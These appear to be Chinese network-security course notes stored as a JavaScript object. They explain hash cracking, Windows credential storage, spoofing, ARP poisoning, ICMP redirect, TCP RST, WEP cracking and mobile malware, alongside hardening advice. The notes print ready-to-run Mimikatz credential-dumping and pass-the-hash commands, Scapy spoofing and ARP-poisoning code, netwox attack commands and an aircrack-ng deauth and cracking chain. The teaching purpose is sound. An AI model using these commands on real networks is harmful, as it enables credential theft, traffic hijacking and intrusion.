        '传统暴力破解每次计算哈希耗费极高 CPU；普通查表需要保存天文数字的 `(明文, 哈希)` 对而磁盘爆满。**彩虹表（Rainbow Tables）**巧妙地交替使用**哈希函数 `H`** 与**归约函数 `R`** 构造定长链条，磁盘**仅存储链首 `p0` 与链尾 `pk`**，破解时反向逐段试算还原：\n```python\n# 彩虹表预计算链示意：p0 --H--> h0 --R--> p1 --H--> h1 ... --R--> pk\ndef build_rainbow_chain(p_start: str, chain_len: int, H, R):\n    p = p_start\n    for _ in range(chain_len):\n        h = H(p)      # 哈希：明文 -> 摘要（如 MD5/NTLM）\n        p = R(h)      # 归约：摘要 -> 候补明文空间\n    return (p_start, p)  # 仅落盘保存 (链首, 链尾)，大幅压缩存储！\n```',
      ],
      [
        '2. 主动/被动口令工具与命令实战',
        '```bash\n# 1. pydictor 生成社工/定制纯文本口令字典\npython pydictor.py -base dL --len 6 8 -o custom.txt\n\n# 2. RainbowCrack 生成与查表破解（扩展名 .rt，支持 CUDA GPU 加速）\nrtgen md5 loweralpha 1 7 0 2400 2000000 0\nrcrack . -h 5f4dcc3b5aa765d61d8327deb882cf99\n\n# 3. 典型工具矩阵：ARCHPR（加密压缩包爆破）、Ophcrack（免费 LM/NTLM 表）、Free Rainbow Tables（.rti 分布式）\n```',
      ],
    ],
    example:
      '【方法选型】拿到未加盐 Windows LM/NTLM 哈希离线文件首选**彩虹表攻击**（Ophcrack/RainbowCrack）；若目标站仍用明文 HTTP 提交登录表单，局域网用 **Wireshark 网络嗅探**可零计算直接拿到明文口令。',
  },
  kp37: {
    sections: [
      [
        '1. Windows LM vs NTLM 哈希生成逻辑对比代码',
        '```python\n# 伪代码直观对比 LM 致命分段缺陷 与 NTLM（UTF-16LE + MD4）\nimport hashlib\n\ndef lm_hash_insecure(password: str) -> bytes:\n    p = password.upper().encode("ascii")[:14].ljust(14, b"\\x00")  # ①全大写 ②截断/补零14B\n    k1, k2 = p[:7], p[7:]                                         # ③硬拆两段 7B（致命！）\n    magic = b"KGS!@#$%"\n    return des_encrypt(k1, magic) + des_encrypt(k2, magic)        # 独立加密，最大破解仅 7B\n\ndef ntlm_hash(password: str) -> str:\n    utf16 = password.encode("utf-16le")                           # 保留大小写与完整长度\n    return hashlib.new("md4", utf16).hexdigest()                  # 128 位 NTLM 哈希\n```',
      ],
      [
        '2. NTLM 质询-应答七步流与 Pass-the-Hash（哈希传递）',
        'NTLM 网络验证确保口令散列不入网：① 客户端本地算口令散列 → ② 发用户名 → ③ 服务器下发随机 Challenge（标准协议 8 字节）→ ④ 客户端用散列加密 Challenge 回传 Response → ⑤ 服务器把三元组转发域控 → ⑥ 域控查 SAM 取散列加密同一 Challenge → ⑦ 一致即通过。\n\n**Pass-the-Hash（PTH）攻击步骤**：正因为步骤④ 直接用 **NTLM 散列**充当密钥加密质询，攻击者一旦用 Mimikatz/`PWDump` 窃得某域管 NTLM 哈希，**根本无需破解明文**即可直接伪造身份横向移动：\n```text\n# Mimikatz 执行 Pass-the-Hash 演示（使用窃得的 NTLM 哈希直接拉起高权限会话）\nmimikatz # privilege::debug\nmimikatz # sekurlsa::pth /user:Administrator /domain:CORP /ntlm:<32位NTLM哈希>\n```',
      ],
    ],
    example:
      '【高频剖析】强口令 `AbcDef123456` 在启用 LM 哈希的旧系统上会被转为 `ABCDEF1` 与 `23456\\0\\0`，后半段只有 5 位有效大写字符加两个空字节，数秒内即被字典或彩虹表彻底攻破！',
  },
  kp38: {
    sections: [
      [
        '1. Windows SAM 三位置与 Mimikatz 完整操作命令',
        'Windows 本地账户哈希保存于 SAM 数据库：`%SystemRoot%\\system32\\config\\SAM`、`%SystemRoot%\\repair\\SAM._`、注册表 `HKLM\\SAM`。早期 Windows WDigest SSP 为兼容 HTTP 摘要认证（RFC 2069/2617）将 AES/3DES 加密后的登录明文缓存在 **`lsass.exe`** 内存中：\n```text\n# 以管理员身份运行 Mimikatz（Win7 等旧系统可直接还原明文口令）\nmimikatz # privilege::debug\nmimikatz # sekurlsa::logonPasswords\n\n# Win10 及以上默认关闭 WDigest 明文缓存（以下注册表设为 1 才会重新开启，防御时应确保为 0）\nHKLM\\System\\CurrentControlSet\\Control\\SecurityProviders\\Wdigest\\UseLogonCredential = 0\n```',
      ],
      [
        '2. Linux `/etc/shadow` 完整结构示例与解析',
        'Linux 将账号公开信息（`/etc/passwd`）与敏感口令哈希（`/etc/shadow`，仅 root 可读）分离存储。观察一条真实格式记录：\n```text\nalice:$6$sAlt9xK2$mV8qZ3pT...hashed...:19500:7:90:7:14::\n  │       │         │                    │   │ │  │ │  └─ 9. 保留字段\n  │       │         │                    │   │ │  │ └─ 8. 账号失效日期(空=永不)\n  │       │         │                    │   │ │  └─ 7. 过期后宽限天数\n  │       │         │                    │   │ └─ 6. 到期前警告天数\n  │       │         │                    │   └─ 5. 密码最长使用期限\n  │       │         │                    └─ 4. 密码最短使用期限\n  │       │         └─ 3. 上次改密距 1970-01-01 天数\n  │       └─ 2. $算法$随机盐$哈希值（$1$=MD5, $2a$=bcrypt, $5$=SHA-256, $6$=SHA-512）\n  └─ 1. 登录用户名\n```',
      ],
    ],
    example:
      '【渗透防御对比】在 Win7 靶机执行 `sekurlsa::logonPasswords` 常可直接看到明文密码；而在默认配置的 Win10/11 主机中 WDigest 显示 `(null)`。在 Linux 若发现 `/etc/shadow` 第 2 字段为 `!` 或 `*`，表示该账号被锁定禁止口令登录。',
  },
  kp39: {
    sections: [
      [
        '1. 加盐慢哈希（PBKDF2/bcrypt）vs 裸快速哈希（MD5）对比代码',
        '```python\nimport hashlib, os, hmac\n\n# ❌ 危险做法：裸 MD5（无盐怕彩虹表，运算极快易被 GPU 每秒百亿次爆破）\nbad_hash = hashlib.md5(b"123456").hexdigest()\n\n# ✅ 安全做法：每用户独立随机盐（16 字节）+ PBKDF2-HMAC-SHA256 慢哈希（高迭代次数）\nsalt = os.urandom(16)\ndigest = hashlib.pbkdf2_hmac("sha256", b"StrongP@ss!2026", salt, iterations=600_000)\nstored_record = f"pbkdf2_sha256$600000${salt.hex()}${digest.hex()}"\n\n# 登录核验使用常量时间比较 hmac.compare_digest 防止时序侧信道攻击！\ncheck = hashlib.pbkdf2_hmac("sha256", b"StrongP@ss!2026", salt, iterations=600_000)\nassert hmac.compare_digest(check, digest)\n```\n生产环境优先选用 **Argon2id**、**bcrypt** 或 **scrypt** 等自带抗 GPU 内存硬化特性的口令派生算法。',
      ],
      [
        '2. Windows 五项本地安全策略与系统加固',
        '控制面板 → 管理工具 → 本地安全策略：① **密码长度最小值**（禁止为 0 允许空密；早期 XP 最多 28 字符）；② **密码必须符合复杂性要求**（长度 ≥ 6、5 类字符中至少含 3 类：大写/小写/数字/非字母数字 `!$#%`/Unicode、不含用户名连续 ≥ 3 字符）；③ **强制密码历史**；④ **密码最长（0–999 天）/最短使用期限**（防用户瞬间刷满历史绕回旧密）；⑤ **账户锁定策略**。系统加固：分区用 **NTFS**、关多余服务/端口、禁匿名空连接。',
      ],
    ],
    example:
      '【策略联动考题】某管理员仅开启“强制密码历史 = 5”却把“密码最短使用期限”设为 0 天，会产生什么漏洞？答：用户可一分钟内连续修改 5 次临时密码，第 6 次合法改回原旧密码，彻底绕过密码历史策略！',
  },
  kp40: {
    sections: [
      [
        '1. TCP/IP 四层缺陷、MITM 与 Python Scapy 原始包构造',
        'TCP/IP 各层普遍缺乏内生认证与加密，衍生被动截获、篡改、中断、伪造四大攻击模式与 **MITM**（Mallory 双向建连转发，如米特尼克拦截克利夫特 Hicom 邮件窃取 0day）。\n```python\n# Python Scapy 构造并发送自定义协议包示例（仅限授权实验网段！）\nfrom scapy.all import IP, TCP, ICMP, send\n\n# ① 伪造源 IP 发送 ICMP Echo 请求（等价于 netwox 41）\nsend(IP(src="172.31.4.180", dst="172.31.4.200") / ICMP(type=8, code=0), verbose=0)\n\n# ② 构造单个伪造源 IP 的 TCP SYN 报文\nsend(IP(src="10.0.0.99", dst="172.31.4.200") / TCP(dport=80, flags="S"), verbose=0)\n```',
      ],
      [
        '2. `Netwox` 工具箱四大必记编号',
        '课程重点演示了多功能发包工具 `netwox number [parameters...]`：\n- **`netwox 41`**：伪造 IP/ICMP 源地址数据包\n- **`netwox 76`**：发动 TCP SYN Flood 泛洪攻击\n- **`netwox 78`**：监听并向指定目标发送 TCP RST 强行重置连接\n- **`netwox 86`**：发动 ICMP 路由重定向劫持攻击',
      ],
    ],
    example:
      '【广义 MITM】课件把第 6 章的 **函数 Hook（钩子）** 与“象棋小白同时约战两位国际大师”都类比为广义中间人模型：本质都是在调用/通信路径上双向拦截请求与响应数据。',
  },
  kp41: {
    sections: [
      [
        '1. `netwox 41` 伪造 ICMP 完整输出与 `nmap -D` 诱饵扫描',
        '还原课件第八章（1）真实实验输出（真实源 IP 为 `172.31.4.210`，伪造为 `172.31.4.180`）：\n```bash\n# 1. netwox 41 伪造源 IP 的 ICMP Echo Request\nnetwox 41 -j 128 -k 1 -l 172.31.4.180 -m 172.31.4.200 -o 8\n# 输出关键字段：\n# IP: version=4, ttl=0x80(128), protocol=1(ICMP), source=172.31.4.180, destination=172.31.4.200\n# ICMP4_echo request: type=8, code=0\n\n# 2. Nmap 诱饵混淆扫描（真实扫描 IP 混入伪造源队列“法不责众”）\nnmap -sS -p 8080 172.31.4.200 -D 172.31.4.180\n```',
      ],
      [
        '2. Off-Path 盲攻六步复盘与四项根治防护',
        '1994 年米特尼克攻陷下村勉主机复盘：① 对受信任主机 B 发动 DoS 使其失能（防回 `RST`）；② 采样预测目标服务器 C 的 TCP ISN；③ 以 `IP(B)` 为源向 C 发 `SYN`；④ C 向 B 回 `SYN+ACK`（因 B 瘫痪无应答）；⑤ 攻击者盲发 `IP(B)` 的 `ACK = 猜测 ISN + 1`；⑥ 建立伪造会话入侵 `r-services`！下村勉借 `tcpdump` 与人工日志分析发觉破案。\n防护四法：**① 随机化 TCP ISN；② 弃用基于 IP 的信任策略改用强认证；③ IPsec/HTTPS 加密；④ 路由器开启 Ingress/Egress Filtering（入/出站源地址过滤）**。',
      ],
    ],
    example:
      '【法律警示】我国《刑法》第 285/286 条严禁未授权入侵、控制与破坏计算机信息系统，一切发包与欺骗实验均必须在完全隔离的本地授权实验靶场内开展！',
  },
  kp42: {
    sections: [
      [
        '1. ARP 欺骗原理与 Scapy 双向投毒演示代码',
        'ARP（RFC 826）动态缓存允许在未发请求时直接接受主动 Reply 刷写，因此攻击者可发动抢答查询、主动投毒或双向网关欺骗：\n```python\n# 授权靶场演示：向受害机与网关双向发送伪造 ARP Reply (op=2)，同时须开启系统 IP 转发！\n# Linux 开启转发命令：sudo sysctl -w net.ipv4.ip_forward=1\nfrom scapy.all import ARP, send\n\n# 欺骗受害主机 A：谎称网关(172.31.4.1) 的 MAC 是攻击机 MAC\nsend(ARP(op=2, psrc="172.31.4.1", pdst="172.31.4.200", hwdst="aa:bb:cc:dd:ee:01"), verbose=0)\n# 欺骗网关：谎称受害主机 A(172.31.4.200) 的 MAC 是攻击机 MAC\nsend(ARP(op=2, psrc="172.31.4.200", pdst="172.31.4.1", hwdst="00:11:22:33:44:55"), verbose=0)\n```',
      ],
      [
        '2. `arp -s` 静态绑定与局域网综合防线',
        '```bash\n# 查看当前动态/静态 ARP 缓存表\narp -a\n# Windows / Linux 静态绑定关键网关 IP 与真实 MAC（防动态投毒覆盖）\narp -s 172.31.4.1 00-11-22-33-44-55\n```同时配合交换机 **DAI（动态 ARP 检测）**、部署 ARP 防火墙、划分 VLAN 缩小广播域，并在应用层坚持 HTTPS/SSH 加密传输。',
      ],
    ],
    example:
      '【“黄蓉交作业”三场景对应】① 抢答老师问询邮箱 → **抢答 ARP 查询**；② 不等提问主动喊“郭靖邮箱是……” → **主动投毒应答**；③ 喊“洪七公换邮箱了” → **网关 ARP 欺骗**（接管全部流量）！',
  },
  kp43: {
    sections: [
      [
        '1. `netwox 86` 攻击命令与受害主机 `route print` 路由表前后对比',
        '还原课件第八章（1）p81–82 真实实验：攻击者 `172.31.4.210` 冒充默认网关 `172.31.4.1` 向受害者 `172.31.4.200` 注入 ICMP Redirect：\n```bash\n# 发动 ICMP 路由重定向劫持（-g 新网关设为攻击机，-i 冒充真网关 IP）\nnetwox 86 -f "host 172.31.4.200" -g 172.31.4.210 -i 172.31.4.1\n```\n对比受害主机攻击前后的 Windows `route print` 路由表（注意新增的两条精确 `/32` 路由直接把流量导给了攻击机 `172.31.4.210`！）：\n```text\n# 攻击前：全部外网流量均发往合法默认网关 172.31.4.1\n0.0.0.0          0.0.0.0          172.31.4.1    172.31.4.200   30\n\n# 攻击后：新增两条 /32 主机路由（Metric=1 优先级高于默认路由！）\n202.106.0.20     255.255.255.255  172.31.4.210  172.31.4.200    1   <-- 被劫持!\n202.108.22.5     255.255.255.255  172.31.4.210  172.31.4.200    1   <-- 被劫持!\n```',
      ],
      [
        '2. ICMP 重定向加固配置',
        '```bash\n# Linux 内核永久禁用接受与发送 ICMP 重定向报文\nsudo sysctl -w net.ipv4.conf.all.accept_redirects=0\nsudo sysctl -w net.ipv4.conf.default.accept_redirects=0\nsudo sysctl -w net.ipv4.conf.all.send_redirects=0\n# 边界防火墙过滤非本地网关或异常类型的 ICMP Type 5 Redirect\nsudo iptables -A INPUT -p icmp --icmp-type redirect -j DROP\n```',
      ],
    ],
    example:
      '【“谎言还是真话”现象】当攻击机 `172.31.4.210` 开启转发把数据包转回同网段的真网关 `172.31.4.1` 时，若攻击机自身协议栈未禁用 `send_redirects`，它会反过来给受害者发 ICMP 重定向说“还是真网关更近”，导致劫持路径瞬间恢复！',
  },
  kp44: {
    sections: [
      [
        '1. TCP RST 协议状态机、`netwox 78` 演示与双向拦截',
        'TCP 首部 `RST` 用于异常强拆连接。收到有效 `SEQ` 的 RST 后：`LISTEN` 忽略；**`SYN_RECEIVED` 退回 `LISTEN`**；**`ESTABLISHED` 及其他状态直接进入 `CLOSE`**。\n```bash\n# 课件实验：监听并自动伪造 TCP RST 重置与 172.*.*.188 相关的所有连接\nnetwox 78 -i "172.*.*.188"\n\n# 报文伪造逻辑：截获 A(SEQ=X, ACK=Y) <-> B(SEQ=Y+1, ACK=X+1)\n# 攻击机 C 伪造 SRC=A, SEQ=X+2, ACK=Y+2, Flags=RST 发往 B，同时伪造 SRC=B 发往 A！\n```',
      ],
      [
        '2. Off-Path 盲攻数学不可行性与四大场景',
        '若不在路径上无法嗅探四元组与当前 `SEQ`，盲猜 32 位 `SEQ`（$$2^{32} \\approx 4.29 \\times 10^9$$）和 16 位随机源端口（$$2^{16} = 65{,}536$$）组合空间高达 $$2^{48}$$；Cisco 研究（Convery & Franz, 2003）表明即便以 62.5 Kpps 发包也需要 **142 年**，实际不可行。典型场景：恶意 DoS、重置入侵连接、云厂商关闭未备案站点（**On-Path**）、GFW 会话阻断。',
      ],
    ],
    example:
      '【思考题】客户端配置内核丢弃一切入站 RST 包能否彻底防御 GFW 或 On-Path RST？答：**不能**，因为 On-Path 节点会**同时向客户端和服务器双向发送伪造 RST**，服务器断连后通信同样终止！',
  },
  kp45: {
    sections: [
      [
        '1. On-Path DNS 欺骗竞赛法则与有状态防火墙代理',
        'On-Path 攻击者嗅探 UDP 53 查询瞬间集齐 IP、源端口、QueryID 与域名，抢先注入虚假应答；按**竞赛法则**，先到的伪造包被采纳、后到的真应答被丢弃（Off-Path Kaminsky 缓存投毒与 SSL 剥离详见 **`kp56`**）。\n防御 SYN Flood 除 SYN Cookie 外，还可部署**有状态防火墙（三次握手代理）**：代理代服务器完成完整握手，将连接状态标为 **NEW / GOOD / BAD**，仅放行 GOOD 至后端。',
      ],
      [
        '2. 四层安全协议栈协同与 IPv6 安全演进',
        '```text\n[应用层]     HTTPS · SSH · SFTP · S/MIME · SET · DNSSEC (BIND: dnssec-validation auto;)\n[传输层]     TLS / SSL  (加密、防篡改、端点认证)\n[网络互联层] IPsec      (AH: 完整性+认证+抗重放 [不加密] | ESP: +机密性加密!)\n[网络接口层] WPA/WPA2/WPA3 · 802.1X 统一接入认证\n```\n**IPv6** 彻底**取消了 ARP 协议**（由邻居发现协议取代），超大地址空间显著抑制主动扫描与蠕虫扩散，原生增强加密与自动配置；但因互联网底层信任锚缺失，欺骗类攻击仍需上层强认证防御。',
      ],
    ],
    example:
      '【协议辨析】需要在网络层同时保障“防窃听（机密性）”与“防篡改（完整性）”时，必须选用 IPsec 的 **ESP** 协议，而不能单独使用 **AH**。',
  },
  kp46: {
    sections: [
      [
        '1. IEEE 802 无线家族、ITU 蜂窝与卫星通信网',
        '无线网络分两大阵营：**IEEE 阵营**含 **802.11（WLAN/WiFi，~100m）**、**802.15（WPAN 个域网，~10m：802.15.1 蓝牙 / 802.15.3 UWB 55Mbps / 802.15.4 ZigBee）**、**802.16（WMAN/WiMax）**；**ITU 阵营**含 2G/2.5G（GSM/GPRS）→ 3G（WCDMA/CDMA2000/TD-SCDMA）→ 4G（LTE）。卫星通信覆盖卫星电话（铱星、天通一号）、卫星广播电视、定位（北斗/GPS/GLONASS/伽利略）、星际互联网及业余无线电卫星（UV 频段，我国持 A 证及以上方可发射，含天宫空间站）。',
      ],
      [
        '2. 802.11 基础架构与终端联网四步流程',
        '802.11 规范物理层与 MAC 层，因无线无法边发边听碰撞而采用 **CSMA/CA（冲突避免）**；工作模式分 **Infrastructure**（经 AP 转发）与 **Ad hoc**（无中心点对点）；标识 **SSID**（WiFi 网络名）与 **BSSID**（AP 的 MAC 地址）。终端入网四步：**信道扫描 → 认证（Authentication）→ 关联（Association）→ DHCP（获取 IP）**。',
      ],
    ],
    example:
      '【概念易错】同一高校内所有教学楼 AP 可广播同一 **SSID**（如 `uestc-wifi`）方便漫游，但每台 AP 无线网卡对应的 **BSSID**（物理 MAC）均唯一！',
  },
  kp47: {
    sections: [
      [
        '1. 802.11 四大安全弱点与威胁',
        '开放空间电波传播带来三大弱点——**无明确物理边界、共享传输介质、难以物理溯源**，直接衍生四大安全威胁：① **窃听**（未加密/弱加密静默抓包）；② **注入**（随意伪造帧注入共享信道）；③ **信道抢占/干扰**（电波抢占或电磁干扰造成 DoS）；④ **身份假冒**（破解口令或伪造合法 MAC 非法接入）。',
      ],
      [
        '2. 无线踩点装备与软件（WarWalking / WarCycling / WarDriving）',
        '侦察硬件：高增益定向/全向天线（10/16/24 dBm，SMA/RP-SMA/MMCX 接口）、支持监听与**帧注入**的无线网卡（**强烈推荐 Linux/Kali**，Windows 网卡通常不支持帧注入）、北斗/GPS 定位模块。软件：Linux 首选 **Kismet**（被动探测强，可发现隐藏 SSID）；Windows 用 **NetStumbler**（对禁广播 SSID 无效，生成 `.ns1` 转 `.kml` 导入 Google Earth）、Cellular-Z 与 JiGLE。',
      ],
    ],
    example:
      '【工具比较】若目标 AP 关闭了 SSID 广播（隐藏网络），Windows 下的 NetStumbler 无法发现它，而 Linux 下的被动监听工具 **Kismet** 仍可捕获其通信并探测出真实 SSID。',
  },
  kp48: {
    sections: [
      [
        '1. 开放/WEP/WPA/WPA2/WPA3 安全演进与 TKIP 历史缺陷',
        'WiFi 加密从弱到强演进：① **开放网络**（全明文）；② **WEP**（RC4 + 24 位明文 IV + CRC32，极易秒破）；③ **WPA**（TKIP = RC4 + 动态重密钥，2008 Tews-Beck 攻破短包解密、2009 Halvorsen 18 分钟可注入 596B 恶意包）；④ **WPA2**（802.11i **AES/CCMP**，企业版配 **802.1X + RADIUS**；个人版怕弱口令爆破且旧端受 KRACK 影响）；⑤ **WPA3**（SAE 蜻蜓握手 + 前向保密）。',
      ],
      [
        '2. 破除误区：MAC 过滤与隐藏 SSID 为何不够安全',
        '**MAC 地址过滤**：802.11 帧头 MAC 全程明文传输（即使加密也不加密帧头），抓包拿到在线合法终端 MAC 后直接修改本机网卡 MAC 即可绕过。**禁止 SSID 广播**：仅在 Beacon 帧隐藏名称，合法终端重连/Probe 仍会暴露真实 SSID（发 Deauth 踢下线更可立即捕获）。企业防御须结合**物理层缩窄覆盖（定向天线）+ 链路层 802.1X/RADIUS + 网络层二次认证隔离**。',
      ],
    ],
    example:
      '【实验复盘】课件理科 1#楼攻击实验 2：破解 WEP 密钥后仍无法上网，原因有二——① 无 DHCP 应答（需先用 `airdecap-ng` 解密抓包查出网段手工配静态 IP）；② 开启了 MAC 白名单（需把网卡 MAC 伪装成抓包所见的活跃主机 MAC）！',
  },
  kp49: {
    sections: [
      [
        '1. WEP 缺陷、SNAP `0xAA` 推导与破解算法演进',
        'WEP 存在四大结构软肋：① 静态共享密钥不轮换；② RC4 流密码弱；③ **24 位 IV 明文传输**（空间仅 $$2^{24} = 16{,}777{,}216$$ 必重复，允许 ARP 重放激发海量包）；④ 无强认证允许伪连接（FakeAuth）。破解关键在于 **802.11 SNAP 标头首字节恒定为 `0xAA`**，因此 `Keystream[0] = Cipher[0] XOR 0xAA`。统计还原 50% 成功率所需抓包量：**FMS（2001，600 万 IV）→ KoreK（2004，70 万 IV）→ PTW（2007，约 4 万完整报文）**；另有 FMS 改进法约 2.42 万报文。',
      ],
      [
        '2. Aircrack-ng 三种场景完整实战 Bash 命令链',
        '套件含 7 组件：`airmon-ng`/`airodump-ng`/`aireplay-ng`/`aircrack-ng`/`airdecap-ng`/`packetforge-ng`/`airtun-ng`。\n```bash\n# 前置：启动监听模式，扫描目标 AP 的 BSSID 与信道\nairmon-ng start wlan0 1\nairodump-ng --ivs -w cap1 -c 1 --bssid <AP_BSSID> wlan0mon\n\n# 场景 1：有客户端且流量大 -> 直接监听收满 IV 后离线破解\naircrack-ng -n 64 -b <AP_BSSID> cap1-01.ivs\n\n# 场景 2：有客户端但流量小 -> Deauth(-0) 抓 ARP 请求后重放放大(-3)\naireplay-ng -0 5 -a <AP_BSSID> -c <STA_MAC> wlan0mon\naireplay-ng -3 -b <AP_BSSID> -h <MY_MAC> wlan0mon\n\n# 场景 3：无客户端 -> 伪关联(-1) + ChopChop(-4)/Fragment(-5) 造包再重放\naireplay-ng -1 0 -e "<SSID>" -a <AP_BSSID> -h <MY_MAC> wlan0mon\naireplay-ng -4 -b <AP_BSSID> -h <MY_MAC> wlan0mon\n# 离线用破出的 WEP 密钥解密捕获流量包\nairdecap-ng -w <HEX_KEY> cap1-01.cap\n```',
      ],
    ],
    example:
      '【Windows 平台局限】Windows 下因网卡驱动通常不支持主动帧注入，只能借 OmniPeek / WinAirCrack 被动傻等约 30 万个 WEP 报文（极慢）；Linux（Kali）支持注入数分钟即可凑够 PTW 所需 4 万包！',
  },
  kp50: {
    sections: [
      [
        '1. Android `AndroidManifest.xml` 高危权限剖析与四大平台案例',
        '审计 Android APK 的第一步是反编译查看 `AndroidManifest.xml` 是否过度索要远超业务范围的敏感权限：\n```xml\n<!-- 恶意 APK 常见过度申请的高危权限组合（AndroidManifest.xml） -->\n<manifest package="com.fake.wallpaper">\n  <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" /> <!-- 开机自启 -->\n  <uses-permission android:name="android.permission.READ_SMS" />               <!-- 窃取验证码 -->\n  <uses-permission android:name="android.permission.SEND_SMS" />               <!-- 恶意扣费/群发 -->\n  <uses-permission android:name="android.permission.READ_CONTACTS" />          <!-- 窃取通讯录社工 -->\n  <uses-permission android:name="android.permission.RECORD_AUDIO" />           <!-- 后台偷听 -->\n  <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/> <!-- 静默诱导装新马 -->\n</manifest>\n```\n课程重点案例：**WinMobile**（Skulls/Cardtrap/Commwarrior）；**Android**（O 泡果奶 2020.10.13 群扩散；**xHelper** 潜伏 NDK 层借 **Dirty COW CVE-2016-5195** 提权改系统分区实现卸载复活）；**iOS**（**XcodeGhost** 污染非官方 Xcode 编译器，AppStore Top 5000 中 76 款感染、影响超 1 亿人，C&C 存在 MITM 漏洞）；**IoT**（2020 捕获 18 万+ 样本，**Mirai** 扫描默认弱口令组网发动史诗级 DDoS）。',
      ],
      [
        '2. 移动终端“收集-分析-检测”蜜罐与 API Hooking 闭环框架',
        '课件（9-1 p14–18）展示的教育部项目三层框架：① **现场收集层**：高低交互式移动蜜罐（模拟智能手机/蓝牙接口与样本服务器）；② **分析中心层**：动静结合分析、特征码自动提取、基于模型检验的行为特征识别，维护样本库/特征码库/抽象行为特征库；③ **移动终端检测层**：轻量化高效多模式特征码匹配 + **API Hooking** 劫持监控敏感系统调用（如拦截短信/通讯录外发与自启）。',
      ],
    ],
    example:
      '【安全启示】XcodeGhost 证明“即使审查极严的封闭 iOS 生态，一旦开发工具链（供应链）被投毒同样大规模沦陷”；Mirai 警示“IoT 设备出厂强制改默认密码与禁非必要 Telnet/SSH 端口是底线”。',
  },
};
